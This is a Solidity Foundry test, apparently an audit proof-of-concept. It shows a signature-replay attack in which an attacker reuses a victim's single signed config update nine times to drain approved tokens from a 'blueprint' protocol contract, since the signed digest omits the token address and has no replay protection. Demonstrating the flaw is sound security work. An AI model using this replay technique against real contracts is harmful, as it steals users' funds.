// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9004_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup(victim);

        bytes32 pid = keccak256("proj-l02");
        bytes32 reqId;
        vm.startPrank(victim);
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
        vm.stopPrank();

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        // victim legitimately signs one config update (normal protocol use)
        string memory cfg = "newconfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        address signer = vm.addr(pk);

        // victim is the signer/owner of the deployment
        require(signer == victim, "signer mismatch");

        uint256 before = mockToken.balanceOf(victim);

        // attacker replays the victim's signature; digest does not bind
        // tokenAddress, and nothing prevents re-execution of the same sig
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 9; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
        }
        vm.stopPrank();

        uint256 after = mockToken.balanceOf(victim);
        assertEq(before - after, 9 * 100e18, "victim not drained by signature replay");
    }

    function _setup(address victim) private {
        // normal owner configuration
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}

